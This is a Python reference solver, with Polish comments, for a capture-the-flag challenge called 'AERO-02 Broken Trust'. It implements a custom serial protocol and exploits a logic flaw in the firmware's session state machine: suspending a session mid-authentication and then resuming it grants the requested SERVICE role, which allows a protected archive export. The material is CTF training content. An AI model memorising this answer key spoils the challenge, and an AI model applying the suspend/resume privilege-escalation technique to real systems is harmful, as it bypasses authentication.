#!/usr/bin/env python3
"""AERO-02 — Broken Trust — referencyjny solver (writeup).

Tryby:
    python3 solve.py                    # LOKALNIE: QEMU + pelny lancuch
                                        # exploita + wydruk archiwum (trening)
    python3 solve.py --remote HOST:PORT # ZDALNIE: ten sam lancuch przeciw
                                        # bridge'owi organizatora + flaga

Solver NIE czyta src/flag.txt i NIE zawiera zaszytej flagi — flaga moze
pochodzic wylacznie z linii "FLAG ..." wyslanej przez bridge organizatora
po rzeczywistym sukcesie ARCHIVE_EXPORT na instancji serwerowej.

Sam buduje ramki LTCP/1 (CRC-32/ISO-HDLC wg publicznej specyfikacji) i sam
parsuje odpowiedzi — zero zaleznosci poza biblioteka standardowa Pythona.

Lancuch exploita (Medium — podatnosc logiczna maszyny stanow):
    SESSION_OPEN -> AUTH_BEGIN(SERVICE) -> [AUTH_CONFIRM -> oczekiwana
    odmowa] -> SESSION_SUSPEND -> SESSION_RESUME -> SESSION_STATUS
    (asercja: role_granted==SERVICE, auth==IN_PROGRESS) -> ARCHIVE_EXPORT.
"""

import os
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.normpath(os.path.join(HERE, ".."))

# --- stale LTCP/1 (publiczna specyfikacja z README zadania) ---

LTCP_MAGIC = b"LT"
LTCP_VERSION = 0x01
LTCP_REQUEST = 0x01
LTCP_RESPONSE = 0x02
LTCP_MAX_PAYLOAD = 256
LTCP_HEADER_SIZE = 12
LTCP_CRC_SIZE = 4

CMD_PING = 0x00000001
CMD_SESSION_OPEN = 0x00000004
CMD_SESSION_STATUS = 0x00000005
CMD_AUTH_BEGIN = 0x00000007
CMD_AUTH_CONFIRM = 0x00000008
CMD_SESSION_SUSPEND = 0x00000009
CMD_SESSION_RESUME = 0x0000000A
CMD_ARCHIVE_EXPORT = 0x0000000B

ROLE_SERVICE = 0x02
AUTH_IN_PROGRESS = 0x01
SESS_ACTIVE = 0x01

ARCHIVE_BLOB_LEN = 192
ARCHIVE_HEADER = b"AERO-RELAY-02 BLACKBOX ARCHIVE v1"

FLAG_RE = re.compile(r"^zeroday\{[A-Za-z0-9_-]+\}$")


class SolveError(RuntimeError):
    """Blad exploita (asercja lancucha / transportu)."""


def crc32(data):
    return zlib.crc32(data) & 0xFFFFFFFF


def build_frame(sequence, command_id, payload=b""):
    """Pelna ramka LTCP/1 (magic + wersja..payload + CRC32 LE)."""
    if len(payload) > LTCP_MAX_PAYLOAD:
        raise SolveError("payload za dlugi: %d" % len(payload))
    body = (bytes((LTCP_VERSION, LTCP_REQUEST))
            + struct.pack("<H", sequence)
            + struct.pack("<I", command_id)
            + struct.pack("<H", len(payload))
            + payload)
    return LTCP_MAGIC + body + struct.pack("<I", crc32(body))


class StreamParser(object):
    """Parser strumienia LTCP/1 z semantyka firmware: uszkodzone ramki
    (zla wersja, dlugosc > 256, zle CRC) sa cicho odrzucane, parser
    synchronizuje sie od kolejnego bajtu. feed() zwraca krotke
    (sequence, command_id, payload) lub None."""

    def __init__(self):
        self._buf = bytearray()
        self._state = 0  # 0=magic_L 1=magic_T 2=hdr 3=payload 4=crc
        self._plen = 0

    def _resync(self, byte):
        self._buf = bytearray()
        self._plen = 0
        if byte == LTCP_MAGIC[0]:
            self._state = 1
        else:
            self._state = 0

    def feed(self, byte):
        if self._state == 0:
            if byte == LTCP_MAGIC[0]:
                self._state = 1
            return None
        if self._state == 1:
            if byte == LTCP_MAGIC[1]:
                self._state = 2
                self._buf = bytearray()
                self._plen = 0
            elif byte == LTCP_MAGIC[0]:
                pass  # 'L' moze rozpoczac kolejna ramke
            else:
                self._state = 0
            return None

        self._buf.append(byte)

        if self._state == 2:
            if len(self._buf) == 1 and byte != LTCP_VERSION:
                self._resync(byte)
                return None
            if len(self._buf) < 10:
                return None
            self._plen = self._buf[8] | (self._buf[9] << 8)
            if self._plen > LTCP_MAX_PAYLOAD:
                self._resync(byte)
                return None
            self._state = 4 if self._plen == 0 else 3
            return None

        if self._state == 3:
            if len(self._buf) == 10 + self._plen:
                self._state = 4
            return None

        # stan 4: CRC
        total = 10 + self._plen + LTCP_CRC_SIZE
        if len(self._buf) < total:
            return None
        body_len = 10 + self._plen
        expected = crc32(bytes(self._buf[:body_len]))
        received = struct.unpack("<I", bytes(self._buf[body_len:total]))[0]
        frame = None
        if expected == received:
            sequence = self._buf[2] | (self._buf[3] << 8)
            command_id = (self._buf[4] | (self._buf[5] << 8)
                          | (self._buf[6] << 16) | (self._buf[7] << 24))
            frame = (sequence, command_id, bytes(self._buf[10:body_len]))
        self._state = 0
        self._buf = bytearray()
        self._plen = 0
        return frame


class LocalQemu(object):
    """Lokalna instancja firmware w QEMU (prywatny socket unix w tmpdir)."""

    def __init__(self, chall, qemu_bin="qemu-system-arm", boot_timeout=20.0):
        self._chall = chall
        self._qemu_bin = qemu_bin
        self._boot_timeout = boot_timeout
        self._proc = None
        self._sock = None
        self._tmpdir = None
        self._parser = StreamParser()

    def __enter__(self):
        self._tmpdir = tempfile.mkdtemp(prefix="aero02-solve-")
        sock_path = os.path.join(self._tmpdir, "uart.sock")
        try:
            self._proc = subprocess.Popen(
                [self._qemu_bin, "-M", "mps2-an385",
                 "-kernel", self._chall,
                 "-display", "none", "-monitor", "none",
                 "-chardev",
                 "socket,id=uart0,path=%s,server=on,wait=on" % sock_path,
                 "-serial", "chardev:uart0",
                 "-serial", "null", "-serial", "null", "-serial", "null",
                 "-no-reboot"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            deadline = time.monotonic() + 10.0
            while not os.path.exists(sock_path):
                if self._proc.poll() is not None:
                    raise SolveError("QEMU zakonczyl sie przy starcie")
                if time.monotonic() > deadline:
                    raise SolveError("QEMU nie utworzyl socketu UART")
                time.sleep(0.02)
            self._sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            self._sock.settimeout(0.2)
            self._sock.connect(sock_path)
            self._wait_ready()
            return self
        except BaseException:
            self.__exit__(None, None, None)
            raise

    def __exit__(self, *exc):
        if self._sock is not None:
            try:
                self._sock.close()
            except OSError:
                pass
            self._sock = None
        if self._proc is not None:
            if self._proc.poll() is None:
                self._proc.terminate()
            try:
                self._proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self._proc.kill()
                self._proc.wait()
            self._proc = None
        if self._tmpdir is not None:
            shutil.rmtree(self._tmpdir, ignore_errors=True)
            self._tmpdir = None
        return False

    def _wait_ready(self):
        """Boot-ping: czeka az firmware odpowiada (QEMU wystartowal)."""
        deadline = time.monotonic() + self._boot_timeout
        seq = 0
        while time.monotonic() < deadline:
            seq += 1
            self._sock.sendall(build_frame(seq, CMD_PING))
            if self._read_frames(1.0):
                return
        raise SolveError("QEMU nie odpowiedzial na boot-ping (timeout)")

    def _read_frames(self, seconds):
        frames = []
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            try:
                chunk = self._sock.recv(4096)
            except socket.timeout:
                if frames:
                    return frames
                continue
            except OSError:
                break
            if not chunk:
                break
            for b in chunk:
                fr = self._parser.feed(b)
                if fr is not None:
                    frames.append(fr)
            if frames:
                return frames
        return frames

    def request(self, sequence, command_id, payload=b"", seconds=5.0):
        self._sock.sendall(build_frame(sequence, command_id, payload))
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            for (seq, cmd, resp) in self._read_frames(
                    max(0.05, deadline - time.monotonic())):
                if (seq, cmd) == (sequence, command_id):
                    return resp
        raise SolveError("brak odpowiedzi na cmd=0x%x seq=%d"
                         % (command_id, sequence))


class RemoteBridge(object):
    """Klient hex-line bridge'a organizatora (nowa instancja QEMU na polaczenie)."""

    def __init__(self, host, port, boot_timeout=20.0):
        self._addr = (host, port)
        self._boot_timeout = boot_timeout
        self._sock = None
        self._buf = b""
        self.flag_line = None

    def __enter__(self):
        try:
            self._sock = socket.create_connection(self._addr, timeout=10)
            self._sock.settimeout(0.3)
            deadline = time.monotonic() + self._boot_timeout
            while True:
                line = self._read_line(deadline)
                if line.startswith("#") and "BRIDGE" in line:
                    break
                if line.startswith(("# BUSY", "# TIMEOUT", "# ERR")):
                    raise SolveError("bridge: %s" % line[2:])
                # pozostale linie '# ...' to komentarze banera/przewodnika
            # gotowosc instancji (QEMU wstaje po polaczeniu): boot-ping
            reply = self.request(1, CMD_PING, seconds=self._boot_timeout)
            if reply != b"\x00PONG":
                raise SolveError("instancja nie jest gotowa: %r" % reply)
            return self
        except BaseException:
            self.__exit__(None, None, None)
            raise

    def __exit__(self, *exc):
        if self._sock is not None:
            try:
                self._sock.close()
            except OSError:
                pass
            self._sock = None
        return False

    def _read_line(self, deadline):
        while b"\n" not in self._buf:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise SolveError("timeout linii bridge'a")
            self._sock.settimeout(remaining)
            chunk = self._sock.recv(4096)
            if not chunk:
                raise SolveError("bridge zamknal polaczenie")
            self._buf += chunk
        raw, self._buf = self._buf.split(b"\n", 1)
        return raw.decode("ascii", "replace").strip()

    def request(self, sequence, command_id, payload=b"", seconds=5.0):
        frame = build_frame(sequence, command_id, payload)
        self._sock.sendall(frame.hex().encode("ascii") + b"\n")
        deadline = time.monotonic() + seconds
        reply = None
        while True:
            line = self._read_line(deadline)
            if line.startswith("FLAG "):
                self.flag_line = line[5:]
                if reply is not None:
                    return reply
                continue
            if line.startswith(("# BUSY", "# TIMEOUT", "# ERR")):
                raise SolveError("bridge: %s" % line[2:])
            if not line or line.startswith("#"):
                continue  # komentarze banera/przewodnika pomijamy
            data = bytes.fromhex(line)
            n = struct.unpack("<H", data[10:12])[0]
            seq = struct.unpack("<H", data[4:6])[0]
            cmd = struct.unpack("<I", data[6:10])[0]
            if (seq, cmd) == (sequence, command_id):
                reply = data[12:12 + n]
                # po sukcesie EXPORT czekamy jeszcze na linie FLAG
                if command_id != CMD_ARCHIVE_EXPORT or reply[:1] != b"\x00":
                    return reply


def find_chall():
    """Lokalizuje firmware: env AERO02_CHALL > repo (challenge/src)."""
    path = os.environ.get("AERO02_CHALL")
    if path and os.path.isfile(path):
        return path
    for candidate in (
            os.path.join(ROOT, "challenge", "chall"),
            os.path.join(ROOT, "src", "build", "chall"),
            os.path.join(ROOT, "src", "chall")):
        if os.path.isfile(candidate):
            return candidate
    raise SolveError("nie znaleziono firmware chall (ustaw AERO02_CHALL)")


def u32(payload, off):
    return struct.unpack("<I", payload[off:off + 4])[0]


def exploit(device, log):
    """Pelny lancuch exploita; zwraca blob archiwum (bytes)."""
    seq = 0

    def nxt():
        nonlocal seq
        seq += 1
        return seq

    # [1] SESSION_OPEN — sesja startuje z rola OPERATOR
    p = device.request(nxt(), CMD_SESSION_OPEN)
    if p[:1] != b"\x00" or len(p) < 6:
        raise SolveError("SESSION_OPEN niepowodzenie: %r" % p[:16])
    sid = u32(p, 1)
    if p[5] != 0x01:
        raise SolveError("SESSION_OPEN: rola przyznana != OPERATOR")
    log("[1] SESSION_OPEN -> OK session_id=%d role_granted=OPERATOR" % sid)

    # [2] AUTH_BEGIN(SERVICE): zadanie roli — NADANIA brak
    p = device.request(nxt(), CMD_AUTH_BEGIN, b"\x02")
    if p != b"\x00\x02\x01":
        raise SolveError("AUTH_BEGIN niepowodzenie: %r" % p[:16])
    log("[2] AUTH_BEGIN(SERVICE) -> OK role_requested=SERVICE auth=IN_PROGRESS")

    # [3] AUTH_CONFIRM: legalna sciezka nie istnieje (odmowa zawsze)
    p = device.request(nxt(), CMD_AUTH_CONFIRM, b"\x00" * 8)
    if p[:1] != b"\x03" or b"GROUND SEGMENT COUNTERSIGN REQUIRED" not in p:
        raise SolveError("AUTH_CONFIRM: nieoczekiwana odpowiedz: %r" % p[:16])
    log("[3] AUTH_CONFIRM -> oczekiwana odmowa (countersignature Ground Segment)")

    # [4] SESSION_SUSPEND: snapshot w trakcie autoryzacji SERVICE
    p = device.request(nxt(), CMD_SESSION_SUSPEND)
    if p[:1] != b"\x00" or len(p) < 6 or u32(p, 1) != sid or p[5] != 0x02:
        raise SolveError("SESSION_SUSPEND niepowodzenie: %r" % p[:16])
    log("[4] SESSION_SUSPEND -> OK session_id=%d state=SUSPENDED" % sid)

    # [5] SESSION_RESUME: PODATNOSC — rola przyznana := rola zadana snapshotu
    p = device.request(nxt(), CMD_SESSION_RESUME, struct.pack("<I", sid))
    if p[:1] != b"\x00" or len(p) < 5:
        raise SolveError("SESSION_RESUME niepowodzenie: %r" % p[:16])
    if (p[1], p[2], p[3], p[4]) != (SESS_ACTIVE, ROLE_SERVICE, ROLE_SERVICE,
                                    AUTH_IN_PROGRESS):
        raise SolveError("SESSION_RESUME: niespodziewany stan: %r" % p[:8])
    log("[5] SESSION_RESUME -> OK state=ACTIVE role_requested=SERVICE "
        "role_granted=SERVICE auth=IN_PROGRESS")

    # [6] SESSION_STATUS: asercja niespojnego stanu bezpieczenstwa
    p = device.request(nxt(), CMD_SESSION_STATUS)
    if p[:1] != b"\x00" or len(p) < 9:
        raise SolveError("SESSION_STATUS niepowodzenie: %r" % p[:16])
    state, rsid = p[1], u32(p, 2)
    requested, granted, auth = p[6], p[7], p[8]
    if (state, rsid, granted, auth) != (SESS_ACTIVE, sid, ROLE_SERVICE,
                                        AUTH_IN_PROGRESS):
        raise SolveError("SESSION_STATUS: exploit niepotwierdzony: %r" % p[:12])
    log("[6] SESSION_STATUS -> OK state=ACTIVE id=%d role_requested=SERVICE "
        "role_granted=SERVICE auth=IN_PROGRESS" % rsid)

    # [7] ARCHIVE_EXPORT: kontrola wylacznie po role_granted
    p = device.request(nxt(), CMD_ARCHIVE_EXPORT, seconds=10.0)
    if p[:1] != b"\x00" or len(p) < 3:
        raise SolveError("ARCHIVE_EXPORT niepowodzenie: %r" % p[:16])
    blob_len = struct.unpack("<H", p[1:3])[0]
    blob = p[3:]
    if blob_len != ARCHIVE_BLOB_LEN or len(blob) != blob_len:
        raise SolveError("ARCHIVE_EXPORT: zla dlugosc blobu %d/%d"
                         % (len(blob), blob_len))
    if not blob.startswith(ARCHIVE_HEADER):
        raise SolveError("ARCHIVE_EXPORT: blob bez naglowka archiwum")
    log("[7] ARCHIVE_EXPORT -> OK archive_len=%d B" % blob_len)
    return blob


def run_local(chall, qemu_bin, log):
    with LocalQemu(chall, qemu_bin) as device:
        blob = exploit(device, log)
    text = blob.rstrip(b"\x00").decode("ascii", "replace").replace("\r\n", "\n")
    print("ARCHIVE:")
    print(text)
    print("[OK] LOCAL: pelny exploit ukonczony, archiwum wyeksportowane "
          "(trening; flage wydaje instancja organizatora)")
    return 0


def run_remote(host, port, log):
    with RemoteBridge(host, port) as device:
        blob = exploit(device, log)
        if device.flag_line is None:
            raise SolveError("bridge nie przekazal flagi po udanym eksporcie")
        flag = device.flag_line.strip()
    if not FLAG_RE.fullmatch(flag):
        raise SolveError("otrzymana flaga ma zly format: %r" % flag)
    print("ARCHIVE-EXPORT na instancji organizatora: OK (%d B)" % len(blob))
    print("FLAG %s" % flag)
    print("[OK] REMOTE: flaga odebrana po realnym eksporcie archiwum")
    return 0


def parse_remote(value):
    host, sep, port = value.rpartition(":")
    if (not sep or not host or any(c.isspace() for c in host)
            or not port.isdigit() or not 1 <= int(port) <= 65535):
        raise ValueError("remote address must be HOST:PORT (port 1..65535)")
    return host, int(port)


def main(argv=None):
    import argparse
    parser = argparse.ArgumentParser(
        description="AERO-02 Broken Trust — referencyjny solver")
    parser.add_argument("--remote", metavar="HOST:PORT",
                        help="bridge organizatora (bez tego: lokalny QEMU)")
    parser.add_argument("--chall",
                        help="sciezka firmware (domyslnie: poszukiwanie w repo)")
    args = parser.parse_args(argv)

    def log(msg):
        print("[+] %s" % msg, flush=True)

    try:
        if args.remote is not None:
            host, port = parse_remote(args.remote)
            return run_remote(host, port, log)
        chall = args.chall or find_chall()
        qemu_bin = os.environ.get("AERO02_QEMU", "qemu-system-arm")
        if shutil.which(qemu_bin) is None:
            raise SolveError("brak %s w PATH (zainstaluj qemu-system-arm)"
                             % qemu_bin)
        return run_local(chall, qemu_bin, log)
    except SolveError as exc:
        print("[FAIL] %s" % exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())




